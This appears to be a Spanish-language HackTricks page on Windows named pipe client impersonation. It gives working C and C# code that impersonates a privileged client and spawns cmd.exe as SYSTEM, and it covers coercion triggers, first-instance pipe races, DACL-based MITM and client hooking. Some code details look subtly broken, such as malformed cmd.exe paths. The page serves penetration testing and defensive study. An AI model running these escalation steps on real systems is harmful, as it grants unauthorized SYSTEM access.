# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Suplantación de identidad de clientes de canalizaciones con nombre

{{#include ../../banners/hacktricks-training.md}}

La suplantación de clientes de canalizaciones con nombre es una primitiva de escalada local de privilegios que permite que un subproceso del servidor de una canalización con nombre adopte el contexto de seguridad de un cliente que se conecta a él. En la práctica, un atacante capaz de ejecutar código con SeImpersonatePrivilege puede obligar a un cliente con privilegios (p. ej., un servicio SYSTEM) a conectarse a una canalización controlada por el atacante y llamar a ImpersonateNamedPipeClient, duplicar el token resultante en un token principal e iniciar un proceso como el cliente (a menudo NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Esta página se centra en la técnica principal. Para ver cadenas de explotación completas que obligan a SYSTEM a conectarse a tu canalización, consulta las páginas de la familia Potato que se indican a continuación.

## <span class="translation-source-anchor" id="tldr"></span>En resumen
- Crear una canalización con nombre: \\.\pipe\<random> y esperar una conexión.
- Hacer que un componente con privilegios se conecte a ella (spooler/DCOM/EFSRPC/etc.).
- Leer al menos un mensaje de la canalización y, luego, llamar a ImpersonateNamedPipeClient.
- Abrir el token de suplantación del subproceso actual, llamar a DuplicateTokenEx(TokenPrimary) y a CreateProcessWithTokenW/CreateProcessAsUser para obtener un proceso SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Requisitos y API clave
- Privilegios que suele necesitar el proceso/subproceso que realiza la llamada:
  - SeImpersonatePrivilege para suplantar correctamente a un cliente que se conecta y usar CreateProcessWithTokenW.
  - Como alternativa, después de suplantar a SYSTEM, puedes usar CreateProcessAsUser, que puede requerir SeAssignPrimaryTokenPrivilege y SeIncreaseQuotaPrivilege (estos privilegios están satisfechos cuando suplantas a SYSTEM).
- API principales utilizadas:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (se debe leer al menos un mensaje antes de la suplantación)
  - ImpersonateNamedPipeClient y RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW o CreateProcessAsUser
- Nivel de suplantación: para realizar acciones útiles localmente, el cliente debe permitir SecurityImpersonation (valor predeterminado para muchos clientes RPC/canales con nombre locales). Los clientes pueden reducir este nivel usando SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION al abrir la canalización.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Flujo de trabajo mínimo de Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Si ImpersonateNamedPipeClient devuelve ERROR_CANNOT_IMPERSONATE (1368), asegúrate de leer primero de la canalización y de que el cliente no haya restringido la suplantación al nivel Identification.
- Se recomienda usar DuplicateTokenEx con SecurityImpersonation y TokenPrimary para crear un token principal apto para iniciar procesos.

## <span class="translation-source-anchor" id="net-quick-example"></span>Ejemplo rápido de .NET
En .NET, NamedPipeServerStream puede suplantar la identidad mediante RunAsClient. Una vez suplantada, duplica el token del subproceso y crea un proceso.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Desencadenantes/coacciones habituales para que SYSTEM se conecte a tu canalización
Estas técnicas fuerzan a servicios con privilegios a conectarse a tu canalización con nombre para que puedas suplantar su identidad:
- Desencadenante RPC de Print Spooler (PrintSpoofer)
- Variantes de activación DCOM/reflexión NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Canalizaciones EFSRPC (EfsPotato/SharpEfsPotato)

Consulta aquí información detallada sobre el uso y la compatibilidad:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Si solo necesitas un ejemplo completo de cómo crear la canalización y suplantar la identidad para iniciar un proceso como SYSTEM mediante un desencadenante de servicio, consulta:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Abuso de IPC mediante canalizaciones con nombre y MITM (ACL, carreras de primera instancia, interceptación de clientes)

Cuando un servicio con privilegios y un proceso con pocos privilegios se comunican mediante `\\.\pipe\...`, trata la canalización como cualquier otro límite de IPC no confiable. Además de la suplantación clásica del lado del servidor, las ACL débiles de las canalizaciones, las marcas de creación inseguras y las decisiones de confianza del lado del cliente pueden convertirse en mecanismos locales de escalada de privilegios.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Enumera primero las canalizaciones candidatas
- Enumera rápidamente las canalizaciones desde PowerShell: `Get-ChildItem \\.\pipe\`
- `pipelist64.exe` de Sysinternals resulta útil para detectar el número de instancias y las canalizaciones de instancia única.
- Da prioridad a los nombres utilizados por servicios que se ejecutan como `SYSTEM`, en especial los de asistentes, actualizadores, lanzadores y agentes de interfaz de usuario.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM mediante DACL permisivas e instancias adicionales de canalización
- Cualquier proceso que pueda comunicarse con un servidor con privilegios ya puede someter su protocolo a fuzzing y buscar verbos privilegiados.<sup>[[7]](#references)</sup>
- El caso más interesante se da cuando la DACL concede `FILE_GENERIC_WRITE`/`GENERIC_WRITE` sobre el objeto de canalización. En las canalizaciones con nombre, esto incluye implícitamente `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` comparte el mismo bit), por lo que un atacante puede crear otra instancia de servidor con el mismo nombre.
- Como las instancias se asignan en orden FIFO, las instancias creadas por el atacante y las legítimas pueden intercalarse: crea una instancia fraudulenta con `CreateNamedPipe`, luego abre la canalización con el mismo nombre mediante `CreateFile` y espera a que un cliente real se conecte a la instancia de servidor fraudulenta.
- Resultado: observar, modificar, retransmitir o desincronizar el IPC privilegiado sin necesidad de controlar el proceso del servidor original.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Carrera de primera instancia en los descriptores de seguridad de las canalizaciones
- `lpSecurityAttributes` solo define la DACL cuando se crea la primera instancia de una canalización con ese nombre.<sup>[[4]](#references)[[7]](#references)</sup>
- Si un servicio con privilegios se inicia tarde y no utiliza `FILE_FLAG_FIRST_PIPE_INSTANCE`, un atacante puede crear primero la canalización con una DACL permisiva y luego permitir que el servicio cree instancias posteriores bajo el contexto de seguridad elegido por el atacante.
- Esto convierte el inicio del servicio en una condición de carrera: gana la primera instancia y luego conéctate a los clientes posteriores o hazles un ataque MITM mediante la ACL debilitada.
- Mitigación para los defensores y punto clave de revisión para los atacantes: comprueba si `CreateNamedPipe(..., dwOpenMode, ...)` incluye `FILE_FLAG_FIRST_PIPE_INSTANCE`. Si no, prueba a crear la instancia antes de que se inicie el servicio.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Las comprobaciones de PID y firma refuerzan la seguridad, pero no constituyen una frontera de seguridad
- Algunos productos intentan restringir el acceso comprobando `GetNamedPipeClientProcessId`, la ruta de la imagen del proceso o el firmante de Authenticode del cliente que se conecta.<sup>[[7]](#references)</sup>
- Esto solo sirve hasta que te inyectas en el cliente legítimo: una vez dentro del proceso de confianza, heredas exactamente el contexto de PID, imagen y firma que espera el servidor.
- En las aplicaciones de escritorio divididas, suele ser más fácil instrumentar el proceso de interfaz o auxiliar con pocos privilegios que atacar directamente el servicio `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Engancha el cliente según su modelo de E/S
- E/S síncrona: intercepta `NtWriteFile` antes de que la llamada al sistema consuma el búfer e inspecciona o modifica `NtReadFile` después de que retorne.<sup>[[7]](#references)</sup>
- E/S superpuesta: guarda el `OVERLAPPED`/`IoStatusBlock` observado en `NtReadFile` y luego inspecciona el búfer cuando finalice `GetOverlappedResult` o la espera correspondiente.
- Puertos de finalización: `GetQueuedCompletionStatus` llega a `NtRemoveIoCompletion`; el `ApcContext` devuelto permite vincularlo con el `OVERLAPPED` utilizado por la lectura original, el punto de referencia adecuado para localizar el búfer ya rellenado.
- Rutinas de finalización (`ReadFileEx`): la rutina de finalización se entrega como una APC. Si quieres manipular los datos devueltos o inyectar respuestas sintéticas, engancha la rutina de finalización real y, para la inyección personalizada, usa un despachador de `QueueUserAPC` con un solo argumento que reconstruya los tres argumentos que espera la rutina.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Notas sobre herramientas
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) hace de proxy para el tráfico de canalizaciones con nombre mediante una DLL auxiliar inyectada y ofrece un flujo de trabajo similar al de Burp para editar y reproducir solicitudes.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) adopta un enfoque basado en Frida y se centra en enganchar `NtReadFile`/`NtWriteFile` y los puntos de enganche asíncronos o de finalización anteriores, y luego reenvía el tráfico a un flujo de edición basado en WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Consideraciones operativas
- Las canalizaciones con nombre tienen baja latencia; las pausas prolongadas mientras editas los búferes pueden bloquear servicios frágiles.<sup>[[7]](#references)</sup>
- Los clientes que usan E/S superpuesta, puertos de finalización o APC requieren enganches distintos de los desvíos simples de `ReadFile`/`WriteFile`.
- La inyección en el cliente de confianza genera mucho ruido y, por lo general, conviene reservarla para el desarrollo de exploits, la ingeniería inversa de protocolos o las pruebas de fuzzing en un laboratorio local.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Solución de problemas y advertencias
- Debes leer al menos un mensaje de la canalización antes de llamar a ImpersonateNamedPipeClient; de lo contrario, obtendrás ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Si el cliente se conecta con SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, el servidor no puede suplantar completamente su identidad; comprueba el nivel de suplantación del token mediante GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW requiere SeImpersonatePrivilege en el proceso que realiza la llamada. Si falla con ERROR_PRIVILEGE_NOT_HELD (1314), usa CreateProcessAsUser después de haber suplantado a SYSTEM.
- Si refuerzas la seguridad de la canalización, asegúrate de que su descriptor de seguridad permita conectarse al servicio de destino; de forma predeterminada, las canalizaciones ubicadas en \\.\pipe son accesibles según la DACL del servidor.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Documentación de Windows: ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: escalada de privilegios mediante canalizaciones con nombre de Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: seguridad y derechos de acceso de las canalizaciones con nombre](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: función CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: servidor de canalización con nombre mediante rutinas de finalización](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap: herramienta proxy para canalizaciones con nombre de Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: interceptación de canalizaciones con nombre de Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: eso_no_es_un_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
